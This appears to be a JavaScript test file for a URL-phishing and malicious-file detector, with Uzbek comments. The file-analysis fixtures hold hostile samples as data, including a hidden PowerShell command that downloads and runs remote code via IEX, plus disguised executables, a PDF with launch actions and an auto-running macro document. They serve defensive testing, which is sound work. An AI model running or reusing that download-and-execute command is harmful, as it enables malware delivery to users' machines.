// Ishga tushirish: node test.js
const assert = require('assert');
const A = require('./analyzer.js');
const { analyze } = A;

const cases = [
  ['https://kun.uz', 'low'],
  ['https://www.google.com/search?q=test', 'low'],
  ['https://github.com/login', 'low'],
  ['http://paypa1-login-verify.xyz/account/update', 'high'],
  ['http://192.168.4.17/payme/confirm.apk', 'high'],
  ['https://xn--pypal-4ve.com/signin', 'high'],
  ['https://google.com@evil-site.tk/login', 'high'],
  ['bit.ly/abc123', 'medium'],
  ['http://secure-update-account.example.com/verify', 'medium'],
];

let failed = 0;
for (const [url, expected] of cases) {
  const r = analyze(url);
  const ok = r.ok && r.level === expected;
  if (!ok) failed++;
  console.log(`${ok ? 'OK  ' : 'FAIL'} ${String(r.score).padStart(3)} ${r.level.padEnd(6)} (kutilgan ${expected}) ${url}`);
}
assert.strictEqual(analyze('').ok, false);
assert.strictEqual(analyze('http://').ok, false);
console.log(failed ? `${failed} ta test xato` : 'Hammasi o\'tdi');
if (failed) process.exit(1);

// ---- Fayl tahlili ----
const { analyzeFile } = require('./analyzer.js');
const enc = s => Uint8Array.from(Buffer.from(s, 'latin1'));
const fileCases = [
  ['hisobot.pdf.exe', enc('MZ\x90\x00' + 'x'.repeat(200) + 'UPX0'), 'high'],
  ['rasm.jpg', enc('\xff\xd8\xff\xe0' + 'JFIF'.repeat(50)), 'low'],
  ['invoice.pdf', enc('%PDF-1.7 /OpenAction /JavaScript (app.alert) /Launch'), 'high'],
  ['photo.jpg', enc('MZ\x90\x00 this program cannot be run in DOS mode'), 'high'],
  ['notes.txt', enc('Salom dunyo'), 'low'],
  ['run.ps1', enc('powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA; IEX (New-Object Net.WebClient).DownloadString("http://x")'), 'high'],
  ['shartnoma.docm', enc('PK\x03\x04' + '\x00'.repeat(26) + 'word/vbaProject.bin AutoOpen'), 'high'],
];
let ff = 0;
for (const [name, bytes, expected] of fileCases) {
  const r = A.combine([analyzeFile(bytes, name).checks]);
  const ok = r.level === expected;
  if (!ok) ff++;
  console.log(`${ok ? 'OK  ' : 'FAIL'} ${String(r.score).padStart(3)} ${r.level.padEnd(6)} (kutilgan ${expected}) ${name}`);
}
if (ff) { console.log(`${ff} ta fayl testi xato`); process.exit(1); }
console.log('Fayl testlari o\'tdi');
